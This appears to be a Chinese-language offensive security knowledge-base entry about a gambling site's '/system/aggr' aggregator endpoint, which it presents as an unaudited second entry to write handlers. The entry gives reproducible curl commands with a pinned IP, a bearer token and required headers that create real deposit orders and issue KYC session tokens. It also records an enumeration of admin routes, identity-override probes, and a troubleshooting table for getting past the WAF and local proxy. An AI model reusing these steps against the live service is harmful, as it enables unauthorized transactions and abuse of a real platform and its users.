# flex /system/aggr：业务写 handler 的等价第二入口

## 1. 结论先行

`/system/aggr?q=<route>` 不是只读镜像，而是与 `/en/*` 业务 handler **完全等价**的第二入口，且支持写面：

| q | 方法 | 结果 | 判据 |
|---|---|---|---|
| `/user/wallet/deposit` | POST | 200/298B，返回 `url=https://checkout.processingpsp.co/hpp/...`、`cpi`、`pkey=pk_live_*`、`alias=SPL_<login>#<seq>` | 本地订单真实创建 + 第三方可支付会话签发 |
| `/user/kyc/init` | POST | 200/353B，返回 `token=_act-jwt-...`、`applicantId`、`driver=sumsub`、`apiURL=https://api.sumsub.com` | Sumsub 实名会话 access token 签发 |
| `/user/kyc/list` | POST | 200/1266B，返回 init/Canceled/Pending 请求记录 | 状态回读 |
| `/user/wallet/withdraw` | POST | 200/143B `1000137`（EUR mifinity min=50）→ 直连侧 `8000903 KYC required` | 金额层与 KYC 门仍生效 |

## 2. 为什么这是「等价第二入口」而非只读

1. 响应结构与直连 `/en/User/wallet/deposit`、`/en/user/kyc/init` 逐字段同构（url/cpi/alias/token/applicantId）。
2. 该路径**不在 `/en` 前缀下**，不经过前端路由层的限流/审计/契约校验。
3. `q` 支持重复批量（一次请求 N 条，按序返回数组），可低成本批量触发写操作。
4. 聚合器自身不挂统一鉴权：`paysystem/get` 匿名 19080B（比带 JWT 的 8724B 更多）、`banner/list` 匿名 8837B；鉴权完全下放给下游 handler。

## 3. 写面复现（必须实测的判据）

```bash
# 1) 建充值单：判据是响应里有 url + cpi + alias，且能被 finance 回读
curl -sS --noproxy '*' --resolve flex.spellwin.com:443:88.216.66.135 \
  -X POST 'https://flex.spellwin.com/system/aggr?q=/user/wallet/deposit' \
  -H 'x-origin: https://spellwingaming.com' -H "Authorization: Bearer $TK" \
  -H 'Content-Type: application/json' \
  -d '{"amount":20,"currency":"EUR","paymethod":"corefy_iframe"}'
# → {"url":"https://checkout.processingpsp.co/hpp/cgi_...","cpi":"cpi_...","pkey":"pk_live_...","alias":"SPL_<login>#<seq>"}

# 2) KYC 会话：判据是 token 可 base64 解出 {"jti":...,"url":"https://api.sumsub.com"} 且 header alg=none
curl ... 'https://flex.spellwin.com/system/aggr?q=/user/kyc/init' -d '{}'
# → {"token":"_act-jwt-eyJhbGciOiJub25lIn0....","applicantId":"...","driver":"sumsub"}
```

## 4. 边界与防误判（必读）

- **身份覆盖无效**：`q=/user/get?user_id=<他人>`、`?login=`、`?userId=` 一律返回本号数据。q 串内参数不参与身份，不能当 IDOR 用。
- **后台路由不存在**：504 条 admin/internal/payment/withdraw 审批类候选批量枚举全部 48B 404（仅 paysystem/get、paysystem/list、user/balance、user/get 4 条命中）。不要把它当后台入口。
- **资金闸门未穿透**：经 aggr 的 withdraw 与直连走完全相同的错误阶梯（`1000137` 金额层 → `8000903` KYC），余额/账本零漂移。**不构成上分、调账、出款。**
- **暴露边界**：主站 `https://<主站域名>/system/aggr` → 301 nginx，不暴露；只有 `flex.<域名>` 边缘可用。
- 内网 gRPC host（如 `grpc-int.whitelabels.tech:50051`）在外部解析为内网地址、不可直连。

## 5. 与既有条目的关系

- kb#1344：三态路由存在性 oracle（46B/404 vs 109B/AUTH-403 vs DATA）+ q 重复批量。
- kb#1150：同信道 gRPC 元数据与 Sequelize 原始 SQL 泄露（NUL 探针）。
- **本条新增**：该信道是**可写**的业务等价入口（真实建单 + KYC 会话签发），这是从「信息泄露」升级为「未授权业务操作面」的关键增量。

## 6. 失败常见原因

| 现象 | 原因 |
|---|---|
| 全 46B 404 | q 少了前导 `/`，或打到了主站前端域而非 flex 边缘域 |
| 403/4546B HTML | 缺 x-origin 头，或被 CDN/WAF 拦 |
| 000 / 响应被改写 | 走了本机 mitm 代理，必须 `--noproxy '*'` |
| deposit 回 1000135 | paymethod 不在该账号币种的 PayMethod 白名单（换 corefy_iframe 或该币种存在的通道） |
| kyc/init 回 403 AUTH | JWT 失效（全局单会话，被同账号重新登录踢掉） |